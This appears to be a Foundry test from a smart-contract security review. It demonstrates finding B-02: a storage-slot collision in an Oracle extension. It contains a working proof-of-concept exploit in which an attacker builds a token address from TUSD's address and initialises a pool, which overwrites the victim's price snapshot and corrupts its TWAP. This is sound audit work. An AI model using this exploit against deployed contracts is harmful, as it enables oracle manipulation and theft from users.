// SPDX-License-Identifier: UNLICENSED
pragma solidity >=0.8.30;

import {Test} from "forge-std/Test.sol";
import {Core} from "../../../src/Core.sol";
import {Oracle} from "../../../src/extensions/Oracle.sol";
import {Positions} from "../../../src/Positions.sol";
import {ICore} from "../../../src/interfaces/ICore.sol";
import {PoolKey} from "../../../src/types/poolKey.sol";
import {PoolConfig} from "../../../src/types/poolConfig.sol";
import {Observation} from "../../../src/types/observation.sol";
import {Snapshot} from "../../../src/types/snapshot.sol";
import {MIN_TICK, MAX_TICK} from "../../../src/math/constants.sol";
import {BMockToken} from "./BMockToken.sol";

/// B-02: Oracle stores Counts at slot `token` and snapshot i at slot `(token << 32) | i`.
/// For a token whose address has >= 32 leading zero bits (e.g. TUSD 0x0000000000085d47...), the address
/// B = (token << 32) | i is itself a valid token address, so anyone can create the Oracle pool (ETH, B)
/// and Oracle writes B's Counts straight over the victim token's snapshot i.
/// Real Core / Oracle / Positions. The victim token is a plain ERC20 mock placed (deployCodeTo) at TUSD's address;
/// the attacker's "token" B needs no code at all.
contract B02_OracleSlotCollision is Test {
    Core core;
    Oracle oracle;
    Positions positions;
    address constant V = 0x0000000000085d4780B73119b644AE5ecd22b376; // TUSD mainnet address (44 leading zero bits)
    address lp = address(0xA11CE);
    address attacker = address(0xBAD);
    uint256 T0 = 1_000_000;

    function setUp() public {
        vm.warp(T0);
        core = new Core();
        address oracleAddr = address(uint160(0x51) << 152); // beforeInit|beforeSwap|beforeUpdatePosition
        deployCodeTo("src/extensions/Oracle.sol:Oracle", abi.encode(ICore(payable(address(core)))), oracleAddr);
        oracle = Oracle(oracleAddr);
        positions = new Positions(ICore(payable(address(core))), address(this), 0, 0);
        deployCodeTo("test/review/B/BMockToken.sol:BMockToken", abi.encode("TUSD", "TUSD", uint8(18)), V);

        // victim oracle pool (ETH, V) at tick 1000
        PoolKey memory key = oracle.getPoolKey(V);
        core.initializePool(key, 1000);
        oracle.expandCapacity(V, 4);

        BMockToken(V).mint(lp, 1e30);
        vm.deal(lp, 100 ether);
        vm.startPrank(lp);
        BMockToken(V).approve(address(positions), type(uint256).max);
        positions.mintAndDeposit{value: 1 ether}(key, MIN_TICK, MAX_TICK, 1 ether, 1e24, 0);
        vm.warp(T0 + 100);
        positions.mintAndDeposit{value: 1 ether}(key, MIN_TICK, MAX_TICK, 1 ether, 1e24, 0); // snapshot 1
        vm.warp(T0 + 200);
        positions.mintAndDeposit{value: 1 ether}(key, MIN_TICK, MAX_TICK, 1 ether, 1e24, 0); // snapshot 2
        vm.stopPrank();
        vm.warp(T0 + 300);
    }

    function _avgTick() internal view returns (int256) {
        uint256[] memory ts = new uint256[](2);
        ts[0] = T0 + 50;
        ts[1] = T0 + 300;
        Observation[] memory o = oracle.getExtrapolatedSnapshotsForSortedTimestamps(V, ts);
        return (int256(o[1].tickCumulative()) - int256(o[0].tickCumulative())) / 250;
    }

    function test_B02_anyoneOverwritesVictimSnapshot() public {
        // honest reading: the price has been at tick 1000 the whole time
        assertEq(_avgTick(), 1000);
        bytes32 slotBefore = vm.load(address(oracle), bytes32((uint256(uint160(V)) << 32) | 1));
        assertEq(Snapshot.wrap(slotBefore).timestamp(), uint32(T0 + 100));

        // attacker: one call, no funds, chooses B so that slot(B) == slot of V's snapshot #1
        address B = address(uint160((uint256(uint160(V)) << 32) | 1));
        PoolKey memory evil = PoolKey({
            token0: address(0), token1: B, config: PoolConfig.wrap(bytes32(uint256(uint160(address(oracle))) << 96))
        });
        vm.prank(attacker);
        core.initializePool(evil, -500000);

        bytes32 slotAfter = vm.load(address(oracle), bytes32((uint256(uint160(V)) << 32) | 1));
        emit log_named_bytes32("V snapshot#1 before", slotBefore);
        emit log_named_bytes32("V snapshot#1 after ", slotAfter);
        assertTrue(slotAfter != slotBefore, "victim snapshot overwritten by attacker's Counts");
        assertEq(Snapshot.wrap(slotAfter).timestamp(), 0, "victim snapshot timestamp is now 0");

        // the victim TWAP is now wrong (or the read reverts)
        try this.avgTickExternal() returns (int256 a) {
            emit log_named_int("avg tick after attack (honest = 1000)", a);
            assertTrue(a != 1000, "victim TWAP changed");
        } catch (bytes memory err) {
            emit log_named_bytes("victim oracle read reverts", err);
        }
    }

    function avgTickExternal() external view returns (int256) {
        return _avgTick();
    }
}
